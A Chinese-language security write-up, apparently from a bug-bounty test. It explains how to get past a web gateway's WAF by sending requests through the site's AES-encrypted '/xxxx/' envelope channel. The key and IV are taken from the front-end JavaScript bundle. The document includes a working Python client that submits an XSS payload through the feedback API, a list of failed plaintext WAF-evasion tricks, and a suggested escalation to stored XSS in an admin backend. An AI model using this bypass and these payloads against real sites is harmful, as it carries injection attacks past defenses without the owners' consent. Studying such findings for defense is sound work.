# /xxxx/ AES 信封绕过「明文 body 型 WAF」

## 结论

同一份请求体，只改变**传输形态**：

| 形态 | 结果 |
|---|---|
| 明文 `POST /site/api/v1/user/feedback/addFeedBack` | HTTP 403（nginx 403 页）或 TLS `UNEXPECTED_EOF` |
| 信封 `POST /xxxx/<b64(AES(ts+path))>` | HTTP 200 `{"status_code":6000,"message":"反馈提交成功"}` |
| 信封回读 `getFeedBackList` | `id=480171`，content 与提交字节完全一致 |

⇒ WAF 只对**明文 body** 做签名/关键词匹配；加密 body 是 base64 随机串，不含任何特征词，网关解密后又直接交后端，WAF 层被整体跳过。

## 前置条件

1. 一个自注册会员账号的 `X-API-TOKEN`（本类站注册只需图片码，无需手机/邮箱）。
2. `pip install pycryptodome requests`。
3. 从前端 bundle（本次为 `index-DwbwssHo.js`，grep `safeSwitch` / `AES` / `/xxxx/`）取：
   - `KEY`（32 字节，AES-256-CBC）
   - `IV`（16 字节）
   - 静态头：`X-API-SITE`（本类为 9037）、`X-API-CLIENT: web`、`X-API-XXX`
   - 路径前缀 `/xxxx/`
   这些常量在 bundle 中是明文的，key 也可能同时以明文头出现，可直接从抓包抄。
4. 本机时钟需准确（路径票据里含 unix 秒）。

> 注意：`/xxxx/` 只绕过 WAF，不绕过鉴权；会员态接口仍需 `X-API-TOKEN`。真正被绕过的只有「网关 WAF 对 body 的检查」这一层。

## 信封构造

```text
POST https://<HOST>/xxxx/<base64( AES-CBC-PKCS7( ts + path ) )>
Content-Type: application/json
X-API-SITE: <站点id>
X-API-CLIENT: web
X-API-XXX: <bundle 里的静态常量>
X-API-TOKEN: <会员 token>

body = base64( AES-CBC-PKCS7( JSON ) )
```

- `ts` = 当前 unix 秒（`int(time.time())`），直接拼在 path 前，无分隔符。
- `path` = 业务路由原文，例如 `/site/api/v1/user/feedback/addFeedBack`（必须精确，网关按此路由）。
- `KEY`/`IV` 与 body 加密共用。

### 最小 Python 客户端

```python
import base64, json, time, requests
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

HOST   = "https://<HOST>"
KEY    = b"<32-byte-key>"      # 前端 bundle 明文常量
IV     = b"<16-byte-iv>"
SITE   = "9037"
CLIENT = "web"
XXX    = "<x-api-xxx>"
TOKEN  = "<member token>"      # 需登录态

def enc(raw: bytes) -> str:
    c = AES.new(KEY, AES.MODE_CBC, IV)
    return base64.b64encode(c.encrypt(pad(raw, 16))).decode()

def call(path: str, obj: dict):
    tok = enc(f"{int(time.time())}{path}".encode())
    hdr = {
        "Content-Type": "application/json",
        "X-API-SITE": SITE,
        "X-API-CLIENT": CLIENT,
        "X-API-XXX": XXX,
        "X-API-TOKEN": TOKEN,
    }
    body = enc(json.dumps(obj, separators=(",", ":")).encode())
    return requests.post(f"{HOST}/xxxx/{tok}", headers=hdr, data=body, timeout=20)

# 1) 提交
print(call("/site/api/v1/user/feedback/addFeedBack", {
    "category": 4,
    "content": '<img src=x onerror=console.log(25944)> padding padding padding',
    "description": "同上",
    "picUrls": "", "orderNo": "",
}).json())

# 2) 回读，确认字节级落库
print(call("/site/api/v1/user/feedback/getFeedBackList",
           {"pageNum": 1, "pageSize": 10}).json())
```

## 三步对照（必须做全）

1. **明文阴性对照**：`POST /site/api/v1/user/feedback/addFeedBack`，同样的 JSON 直连 → 403 / TLS 断连。
2. **信封阳性**：同一 JSON 走 `/xxxx/` → 200 且 `status_code=6000`。
3. **回读取证**：`getFeedBackList` 取到同一条记录，content 与提交完全一致（排除前端假成功/后端二次过滤）。

## 明文侧已被证否的绕过手法（不要重复试）

同一目标上逐个提交、全部 403 或断连：

- HTML 实体：`&#x6f;nerror`
- 属性名断行/制表：`onerror\n=`、`onerror\t=`
- 斜杠代替空格：`<img/src=x/onerror=>`
- 大小写混写：`OnErRoR=`
- 换事件：`onpointerover=`
- 换 Content-Type：`text/plain`、`multipart/form-data`
- 同名 JSON 键重复
- `o/**/nerror=` 能过 WAF，但浏览器不认该属性名

⇒ 该类 WAF 的判定是「明文关键词/属性名匹配」，语法级花活无用，**换编码信封才是通解**。

## 影响面与限制

- **通用面**：所有走 body 的检查（output encoding validation、query parameter validation、命令注入、模板注入等）都可借此把载荷送到后端，只要该业务路由同时存在于 `/xxxx/` 信道。
- **本目标限制**：会员端反馈页是文本插值转义，站点 `v-html` 组件只接收后台配置字段，故**未取得站内实际脚本执行**（因此定级 low）。
- **潜在升级路径**：若反馈内容在代理后台（另一主机，可能 out-of-scope）被 HTML 渲染，即变成跨角色存储型 XSS；验证前需确认范围与渲染点。

## 常见失败原因

- `ts` 与服务器偏差过大 → 路径票据解密失败（无业务码）。
- `path` 写成蜜罐/错误路由 → 404 或 6008。
- KEY/IV 取错（h5 与 web 可能各一套，`X-API-CLIENT` 也必须匹配）。
- 漏 `X-API-TOKEN` → 鉴权失败（6001 类），不是 WAF 问题。
- 只在明文侧换编码，没走信封 → 永远 403。
